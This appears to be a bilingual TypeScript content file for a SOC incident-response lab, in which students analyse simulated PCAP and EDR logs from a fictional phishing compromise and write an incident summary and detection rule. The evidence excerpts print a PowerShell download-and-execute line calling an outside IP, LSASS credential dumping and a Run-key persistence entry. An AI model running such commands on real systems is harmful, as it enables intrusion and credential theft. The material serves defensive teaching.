import type { Block, L10n } from '../types';

// Online version of P6-3-SOC_Exercise3_IncidentResponse_20261125.01. Evidence excerpts kept verbatim.
const b = (en: string, fr: string): L10n => ({ en, fr });
const long = (id: string, en: string, fr: string): Block => ({ type: 'question', q: { id, kind: 'long', prompt: b(en, fr) } });

export const p63Content: Block[] = [
  { type: 'h2', id: 'brief', text: b('Mission brief', 'Ordre de mission') },
  { type: 'p', text: b('PCAP. EDR logs. Live IoCs. One incident summary.', 'PCAP. Journaux EDR. IoC réels. Un rapport d’incident.') },
  { type: 'table', head: [b('Format', 'Format'), b('Deliverable', 'Livrable'), b('Tools', 'Outils'), b('Time', 'Durée')], rows: [
    [b('Individual lab assignment', 'Travail de lab individuel'), b('One-page incident summary', 'Rapport d’incident d’une page'), 'Wireshark, EDR logs, VirusTotal', b('20 min individual + 15 min class', '20 min en individuel + 15 min en classe')],
  ] },
  { type: 'p', text: b('You have been assigned to investigate a security incident at Meridian Logistics, a freight management company with 600 employees. The security platform flagged anomalous activity on endpoint FIN-LT-07, a finance department laptop belonging to user s.haddad. The incident occurred on a Tuesday morning during normal business hours, making it initially ambiguous.', 'Vous êtes chargé d’enquêter sur un incident de sécurité chez Meridian Logistics, une société de gestion du fret de 600 employés. La plateforme de sécurité a signalé une activité anormale sur le poste FIN-LT-07, un portable du service finance appartenant à l’utilisateur s.haddad. L’incident a eu lieu un mardi matin, pendant les heures de bureau, ce qui le rendait ambigu au départ.') },
  { type: 'p', text: b('You have two evidence files: a network capture (PCAP) and an EDR telemetry export. Your mission is to analyze the evidence, identify the attack type, extract all indicators of compromise, write a one-page incident summary for your SOC manager, and propose a detection rule to prevent recurrence.', 'Vous disposez de deux fichiers de preuves : une capture réseau (PCAP) et un export de télémétrie EDR. Votre mission : analyser les preuves, identifier le type d’attaque, extraire tous les indicateurs de compromission, rédiger un rapport d’incident d’une page pour votre responsable SOC, et proposer une règle de détection pour éviter que cela se reproduise.') },
  { type: 'callout', tone: 'tip', title: b('Evidence package', 'Dossier de preuves'), text: b('PCAP file: meridian_incident_2026-04-15.pcap | EDR log: fin-lt-07_edr_export.json | Both files are in the evidence zip in the files card above. Load the PCAP in Wireshark. Open the EDR log in your preferred text editor or SIEM.', 'Fichier PCAP : meridian_incident_2026-04-15.pcap | Journal EDR : fin-lt-07_edr_export.json | Les deux fichiers sont dans le zip de preuves, dans la carte des fichiers ci-dessus. Ouvrez le PCAP dans Wireshark. Ouvrez le journal EDR dans votre éditeur de texte ou votre SIEM.') },

  { type: 'h2', id: 'timeline', text: b('Known timeline · what the system saw', 'Chronologie connue · ce que le système a vu') },
  { type: 'p', text: b('The following events were automatically flagged by the security platform before analyst involvement. This is your starting point, not your conclusion.', 'Les événements suivants ont été signalés automatiquement par la plateforme de sécurité avant l’intervention d’un analyste. C’est votre point de départ, pas votre conclusion.') },
  { type: 'table', head: [b('Time (UTC)', 'Heure (UTC)'), b('System', 'Système'), b('Event description', 'Description de l’événement')], rows: [
    ['08:41:03', 'Email Gateway', b('Inbound email to s.haddad@meridian.com · Subject: ‘Urgent: Invoice #INV-2024-8841 Overdue’. Attachment: Invoice_8841.pdf.exe (disguised extension)', 'E-mail entrant pour s.haddad@meridian.com · Objet : ‘Urgent: Invoice #INV-2024-8841 Overdue’. Pièce jointe : Invoice_8841.pdf.exe (extension déguisée)')],
    ['08:41:47', 'EDR · FIN-LT-07', b('File write: C:\\Users\\s.haddad\\Downloads\\Invoice_8841.pdf.exe (SHA256: a3f4...)', 'Écriture de fichier : C:\\Users\\s.haddad\\Downloads\\Invoice_8841.pdf.exe (SHA256 : a3f4...)')],
    ['08:42:11', 'EDR · FIN-LT-07', b('Process created: Invoice_8841.pdf.exe → spawned cmd.exe → spawned powershell.exe', 'Processus créé : Invoice_8841.pdf.exe → lance cmd.exe → lance powershell.exe')],
    ['08:42:19', 'EDR · FIN-LT-07', "PowerShell: IEX(New-Object Net.WebClient).DownloadString('http://185.220.101.89/stage2.ps1')"],
    ['08:42:31', 'Firewall / PCAP', b('Outbound TCP 80 to 185.220.101.89 · GET /stage2.ps1 (1st stage download)', 'Sortant TCP 80 vers 185.220.101.89 · GET /stage2.ps1 (téléchargement du 1er étage)')],
    ['08:43:05', 'PCAP', b('Outbound TCP 443 to 91.92.251.103 · encrypted, 60-second beacon interval begins', 'Sortant TCP 443 vers 91.92.251.103 · chiffré, début d’une balise toutes les 60 secondes')],
    ['08:51:22', 'EDR · FIN-LT-07', b('LSASS memory access: powershell.exe → lsass.exe (credential dumping indicator)', 'Accès à la mémoire de LSASS : powershell.exe → lsass.exe (indicateur de vol d’identifiants)')],
    ['08:54:40', 'EDR · FIN-LT-07', b('File created: C:\\Windows\\Temp\\svch0st.exe (note: zero not ‘o’)', 'Fichier créé : C:\\Windows\\Temp\\svch0st.exe (attention : zéro et non ‘o’)')],
    ['08:55:01', 'PCAP', b('DNS query: secure-meridian-update[.]xyz → resolved to 91.92.251.103 (C2 domain)', 'Requête DNS : secure-meridian-update[.]xyz → résolu en 91.92.251.103 (domaine C2)')],
    ['09:12:44', 'PCAP', b('Outbound SMTP to external MX · 3 emails sent from s.haddad account to external address', 'SMTP sortant vers un MX externe · 3 e-mails envoyés depuis le compte s.haddad vers une adresse externe')],
  ] },

  { type: 'h2', id: 'pcap', text: b('Evidence file 1 · PCAP excerpt (Wireshark export)', 'Preuve 1 · Extrait du PCAP (export Wireshark)') },
  { type: 'p', text: b('A representative excerpt from the PCAP file, shown as a Wireshark text export. The lab file holds the full packet capture. Study the patterns carefully: timing, destination IPs, protocol and payload sizes tell a story.', 'Un extrait représentatif du fichier PCAP, présenté comme un export texte de Wireshark. Le fichier du lab contient la capture complète. Étudiez les schémas avec attention : le rythme, les IP de destination, le protocole et la taille des données racontent une histoire.') },
  { type: 'code', lang: 'text', title: 'Section A · Initial dropper download (08:42:31 UTC)', copy: false, code: `No.  Time           Source          Destination     Proto  Len   Info
──────────────────────────────────────────────────────────────────────────────
1    08:42:31.004   10.10.5.47      185.220.101.89  TCP    66    49312→80 [SYN]
2    08:42:31.082   185.220.101.89  10.10.5.47      TCP    66    80→49312 [SYN,ACK]
3    08:42:31.083   10.10.5.47      185.220.101.89  HTTP   389   GET /stage2.ps1 HTTP/1.1
                                                                 Host: 185.220.101.89
                                                                 User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
4    08:42:31.201   185.220.101.89  10.10.5.47      HTTP   8741  HTTP/1.1 200 OK [application/octet-stream]
                                                                 Content-Length: 8675  Content-Type: application/octet-stream
5    08:42:31.205   10.10.5.47      185.220.101.89  TCP    54    [ACK] seq=390 ack=8742` },
  { type: 'code', lang: 'text', title: 'Section B · C2 beacon traffic (08:43:05 – 09:13:05 UTC, every ~60 s)', copy: false, code: `No.  Time           Source          Destination     Proto    Len   Info
──────────────────────────────────────────────────────────────────────────────
12   08:43:05.881   10.10.5.47      91.92.251.103   TLSv1.2  571   Client Hello
                                                                   SNI: secure-meridian-update[.]xyz
13   08:43:05.960   91.92.251.103   10.10.5.47      TLSv1.2  1514  Server Hello / Certificate
                                                                   Subject: CN=secure-meridian-update.xyz  Issuer: Let's Encrypt R3
                                                                   Cert valid from: 2026-04-15 (3 days before incident)
14   08:43:06.011   10.10.5.47      91.92.251.103   TLSv1.2  426   Application Data len=372
...
27   08:44:06.003   10.10.5.47      91.92.251.103   TLSv1.2  426   Application Data len=372  ← exactly 60s
41   08:45:06.001   10.10.5.47      91.92.251.103   TLSv1.2  426   Application Data len=372  ← exactly 60s
..   (30 more identical packets at 60-second intervals)` },
  { type: 'code', lang: 'text', title: 'Section C · DNS resolution + outbound email (08:55:01 and 09:12:44 UTC)', copy: false, code: `No.  Time           Source          Destination     Proto  Len   Info
──────────────────────────────────────────────────────────────────────────────
89   08:55:01.220   10.10.5.47      10.10.1.10      DNS    85    Standard query A secure-meridian-update.xyz
90   08:55:01.231   10.10.1.10      10.10.5.47      DNS    101   Standard query response A 91.92.251.103
203  09:12:44.001   10.10.5.47      10.10.1.25      SMTP   512   MAIL FROM: s.haddad@meridian.com
204  09:12:44.110   10.10.5.47      10.10.1.25      SMTP   1024  DATA (attachment: employee_credentials.xlsx)
205  09:12:48.330   10.10.5.47      10.10.1.25      SMTP   512   RCPT TO: exfil2024@protonmail.com` },

  { type: 'h2', id: 'edr', text: b('Evidence file 2 · EDR log excerpt (CrowdStrike Falcon)', 'Preuve 2 · Extrait du journal EDR (CrowdStrike Falcon)') },
  { type: 'p', text: b('These events are extracted from the EDR telemetry for host FIN-LT-07. EDR logs record process creation, file activity, network connections and behavioral detections. Read them in sequence: the process tree reveals the attack chain.', 'Ces événements sont extraits de la télémétrie EDR de l’hôte FIN-LT-07. Les journaux EDR enregistrent les créations de processus, l’activité sur les fichiers, les connexions réseau et les détections comportementales. Lisez-les dans l’ordre : l’arbre des processus révèle la chaîne d’attaque.') },
  { type: 'code', lang: 'text', title: 'Event block 1 · Malicious file execution chain (08:41:47 – 08:42:31)', copy: false, code: `[EDR EVENT] ProcessCreate
Timestamp  : 2026-04-15T08:41:47.221Z
Hostname   : FIN-LT-07
User       : MERIDIAN\\s.haddad
ParentProc : C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE (PID 4412)
NewProc    : C:\\Users\\s.haddad\\Downloads\\Invoice_8841.pdf.exe (PID 7801)
SHA256     : a3f4c9d1e2b5f8a7c6d0e9f3b2a1c8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a2b1
Signed     : FALSE | Prevalence: First-seen globally

[EDR EVENT] ProcessCreate (child of PID 7801)
Timestamp  : 2026-04-15T08:42:09.004Z
NewProc    : C:\\Windows\\System32\\cmd.exe (PID 8204)
CmdLine    : cmd.exe /c powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand
             JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4...
[DECODED]  : IEX(New-Object Net.WebClient).DownloadString('http://185.220.101.89/stage2.ps1')` },
  { type: 'code', lang: 'text', title: 'Event block 2 · Credential dumping + persistence (08:51:22 – 08:54:40)', copy: false, code: `[EDR ALERT] SuspiciousProcessAccess — LSASS Credential Dumping
Timestamp  : 2026-04-15T08:51:22.887Z
Source PID : 8204 (powershell.exe)
Target PID : 632 (lsass.exe — Windows credential store)
AccessMask : 0x1410 (PROCESS_VM_READ | PROCESS_QUERY_INFO)
Technique  : T1003.001 — OS Credential Dumping: LSASS Memory

[EDR EVENT] FileCreate
Timestamp  : 2026-04-15T08:54:40.113Z
Path       : C:\\Windows\\Temp\\svch0st.exe (typosquat: zero not 'o')
SHA256     : 7b2e1f4a9d3c8e5b6a0f7d2c1e8b4a9f3d6c2e1b8a5f4c7d0e3b2a1f9e8c7d6
Parent     : powershell.exe | Signed: FALSE | First-seen: 2 days ago

[EDR EVENT] RegistrySetValue — Persistence Mechanism
Timestamp  : 2026-04-15T08:54:55.002Z
Key        : HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run
Value      : WindowsUpdateHelper → C:\\Windows\\Temp\\svch0st.exe
Technique  : T1547.001 — Boot/Logon Autostart: Registry Run Keys` },
  { type: 'code', lang: 'text', title: 'Event block 3 · Network IOCs recorded by EDR (08:43 – 09:13)', copy: false, code: `[EDR EVENT] NetworkConnect (outbound)
Process    : powershell.exe (PID 8204)
Remote IP  : 185.220.101.89   Port: 80    Protocol: HTTP
Remote IP  : 91.92.251.103    Port: 443   Protocol: TLS (beacon)
Domain     : secure-meridian-update[.]xyz → 91.92.251.103

[EDR EVENT] NetworkConnect (outbound SMTP)
Process    : OUTLOOK.EXE (PID 4412) — session hijacked post-credential dump
Remote IP  : 10.10.1.25 (internal mail relay)   Port: 25
Attachment : employee_credentials.xlsx (exfiltrated via email)
Recipient  : exfil2024@protonmail.com` },
  { type: 'callout', tone: 'tip', title: b('Analyst hint · read the process tree', 'Indice d’analyste · lisez l’arbre des processus'), text: b('The most important question when reading EDR logs: what spawned what? OUTLOOK.EXE → Invoice_8841.pdf.exe → cmd.exe → powershell.exe is a classic spear-phishing execution chain. Each arrow is an escalation of trust abuse. Map this tree before answering any question.', 'La question la plus importante en lisant des journaux EDR : qui a lancé quoi ? OUTLOOK.EXE → Invoice_8841.pdf.exe → cmd.exe → powershell.exe est une chaîne d’exécution typique de spear-phishing. Chaque flèche est une étape de plus dans l’abus de confiance. Tracez cet arbre avant de répondre aux questions.') },

  { type: 'h2', id: 'tasks', text: b('Your tasks · investigation and analysis', 'Vos tâches · enquête et analyse') },
  { type: 'step', n: 'Q1', title: b('Identify the attack type', 'Identifier le type d’attaque'), blocks: [
    long('p63-q1-1', '1. Name the attack type(s) observed. Is this a single technique or a multi-stage attack?', '1. Nommez le ou les types d’attaque observés. Est-ce une technique unique ou une attaque en plusieurs étapes ?'),
    long('p63-q1-2', '2. Map each stage to a MITRE ATT&CK tactic (e.g. Initial Access → Execution → Persistence → Exfiltration).', '2. Associez chaque étape à une tactique MITRE ATT&CK (par ex. Initial Access → Execution → Persistence → Exfiltration).'),
    long('p63-q1-3', '3. What made this attack initially ambiguous (occurring during business hours, legitimate-looking email)?', '3. Qu’est-ce qui rendait l’attaque ambiguë au départ (heures de bureau, e-mail d’apparence légitime) ?'),
  ] },
  { type: 'step', n: 'Q2', title: b('Extract all indicators of compromise (IOCs) from the evidence', 'Extraire tous les indicateurs de compromission (IOC) des preuves'), blocks: [
    { type: 'question', q: { id: 'p63-q2', kind: 'table', prompt: b('IOC table', 'Tableau des IOC'), columns: [b('IoC type', 'Type d’IoC'), b('Value (from evidence)', 'Valeur (tirée des preuves)'), b('Significance / context', 'Importance / contexte')], rows: 10, rowLabels: [
      b('IP address', 'Adresse IP'), b('IP address', 'Adresse IP'), b('Domain', 'Domaine'), b('Domain', 'Domaine'), b('File hash (SHA256)', 'Empreinte (SHA256)'), b('File hash (SHA256)', 'Empreinte (SHA256)'), b('File path', 'Chemin de fichier'), b('Email address', 'Adresse e-mail'), 'URL / URI', b('Registry key', 'Clé de registre'),
    ] } },
  ] },
  { type: 'step', n: 'Q3', title: b('Apply the OODA loop: what did the attacker do at each stage?', 'Appliquer la boucle OODA : qu’a fait l’attaquant à chaque étape ?'), blocks: [
    long('p63-q3-1', '1. Using the kill chain, describe attacker actions at: Initial Access, Execution, Persistence, Credential Access, Exfiltration.', '1. À l’aide de la chaîne d’attaque, décrivez les actions de l’attaquant aux étapes : Initial Access, Execution, Persistence, Credential Access, Exfiltration.'),
    long('p63-q3-2', '2. At which stage could the attack have been stopped? What control was missing?', '2. À quelle étape l’attaque aurait-elle pu être stoppée ? Quel contrôle manquait ?'),
    long('p63-q3-3', '3. How long was the dwell time (first compromise to detection)?', '3. Quelle a été la durée de présence (de la première compromission à la détection) ?'),
  ] },
  { type: 'step', n: 'Q4', title: b('Containment actions: what do you do right now?', 'Actions de confinement : que faites-vous maintenant ?'), blocks: [
    long('p63-q4-1', '1. List your immediate containment steps in priority order (isolate, revoke, block...).', '1. Listez vos mesures de confinement immédiates par ordre de priorité (isoler, révoquer, bloquer...).'),
    long('p63-q4-2', '2. Which accounts must be considered compromised? What is the blast radius?', '2. Quels comptes faut-il considérer comme compromis ? Quel est le rayon d’impact ?'),
    long('p63-q4-3', '3. What do you tell s.haddad? Does the user know they were the attack vector?', '3. Que dites-vous à s.haddad ? L’utilisateur sait-il qu’il a été le vecteur de l’attaque ?'),
  ] },

  { type: 'h2', id: 'deliverable', text: b('Deliverable · incident summary and detection rule', 'Livrable · rapport d’incident et règle de détection') },
  { type: 'step', n: 'T5', title: b('One-page incident summary (SOC manager report)', 'Rapport d’incident d’une page (pour le responsable SOC)'), blocks: [
    { type: 'p', text: b('Complete the structured report below. This is your deliverable. Write as if submitting to your SOC manager. Be precise, professional and actionable. Avoid jargon where plain language is clearer.', 'Complétez le rapport structuré ci-dessous. C’est votre livrable. Rédigez comme si vous le remettiez à votre responsable SOC. Soyez précis, professionnel et concret. Évitez le jargon quand un langage simple est plus clair.') },
    { type: 'table', head: [b('Incident summary report', 'Rapport d’incident'), b('Meridian Logistics', 'Meridian Logistics')], rows: [
      [b('Incident ID', 'ID de l’incident'), 'INC-2026-04-15-001'],
      [b('Date / time', 'Date / heure'), b('2026-04-15 | 08:41 UTC, ongoing', '2026-04-15 | 08:41 UTC, en cours')],
      [b('Affected host', 'Hôte touché'), b('FIN-LT-07 (s.haddad, Finance Dept.)', 'FIN-LT-07 (s.haddad, service finance)')],
    ] },
    { type: 'question', q: { id: 'p63-t5-name', kind: 'short', prompt: b('Analyst name', 'Nom de l’analyste') } },
    { type: 'question', q: { id: 'p63-t5-sev', kind: 'single', prompt: b('Severity (your rating)', 'Gravité (votre évaluation)'), options: [b('Critical', 'Critique'), b('High', 'Élevée'), b('Medium', 'Moyenne'), b('Low', 'Faible')] } },
    { type: 'question', q: { id: 'p63-t5-type', kind: 'short', prompt: b('Attack type', 'Type d’attaque') } },
    long('p63-t5-exec', 'Executive summary (2–3 sentences)', 'Résumé pour la direction (2–3 phrases)'),
    long('p63-t5-narr', 'Attack narrative (step by step, plain language)', 'Déroulé de l’attaque (étape par étape, en langage simple)'),
    long('p63-t5-iocs', 'IOCs (key 5 only)', 'IOC (les 5 principaux uniquement)'),
    long('p63-t5-impact', 'Business impact', 'Impact sur l’activité'),
    long('p63-t5-actions', 'Immediate actions taken', 'Actions immédiates menées'),
    long('p63-t5-next', 'Recommended next steps', 'Prochaines étapes recommandées'),
    long('p63-t5-gap', 'Detection gap identified', 'Lacune de détection identifiée'),
  ] },
  { type: 'step', n: 'T6', title: b('Propose a new detection rule', 'Proposer une nouvelle règle de détection'), blocks: [
    { type: 'p', text: b('Write one detection rule that would catch this specific attack in the future. Use Sigma-style pseudo-syntax (you do not need to write valid Sigma YAML, but your rule must be logically sound). Copy the template, fill it in, then paste your rule below.', 'Rédigez une règle de détection qui attraperait cette attaque à l’avenir. Utilisez une pseudo-syntaxe de type Sigma (pas besoin d’un YAML Sigma valide, mais la règle doit être logique). Copiez le modèle, complétez-le, puis collez votre règle ci-dessous.') },
    { type: 'code', lang: 'yaml', title: 'Sigma-style template', code: `title      : [Your rule title here]
status     : experimental
description: [Describe what this rule detects and why]
references : [MITRE ATT&CK technique ID]
author     : [Your name]
detection:
  selection:
    [field name, e.g. EventID / CommandLine / DestinationIP]:
      - [value or pattern to match]
      - [additional values or wildcards]
  condition: selection
falsepositives:
  - [List scenarios that could trigger this rule legitimately]
level: [low / medium / high / critical]` },
    { type: 'question', q: { id: 'p63-t6-rule', kind: 'long', prompt: b('Your detection rule', 'Votre règle de détection') } },
  ] },
  { type: 'step', n: 'Q7', title: b('Detection rule reflection', 'Réflexion sur la règle de détection'), blocks: [
    long('p63-q7-1', '1. Why did you choose this specific behavior to detect (vs. a different stage of the attack)?', '1. Pourquoi avoir choisi de détecter ce comportement précis (plutôt qu’une autre étape de l’attaque) ?'),
    long('p63-q7-2', '2. What is the expected false positive rate? How would you tune it to reduce noise?', '2. Quel taux de faux positifs attendez-vous ? Comment l’ajusteriez-vous pour réduire le bruit ?'),
    long('p63-q7-3', '3. If the attacker changes one thing, what would break your rule? How would you make it resilient?', '3. Si l’attaquant change une seule chose, qu’est-ce qui casserait votre règle ? Comment la rendre robuste ?'),
  ] },
  { type: 'callout', tone: 'checkpoint', title: b('Learning objective', 'Objectif pédagogique'), text: b('After this exercise: (1) analyze PCAP and EDR evidence to reconstruct an attack chain; (2) extract and classify all IOCs from real-format log evidence; (3) write a professional incident summary a manager can act on; (4) propose a detection rule grounded in observed adversary behavior, not assumptions.', 'À l’issue de cet exercice : (1) analyser des preuves PCAP et EDR pour reconstituer une chaîne d’attaque ; (2) extraire et classer tous les IOC à partir de journaux au format réel ; (3) rédiger un rapport d’incident professionnel sur lequel un responsable peut agir ; (4) proposer une règle de détection fondée sur le comportement observé de l’adversaire, et non sur des suppositions.') },
];
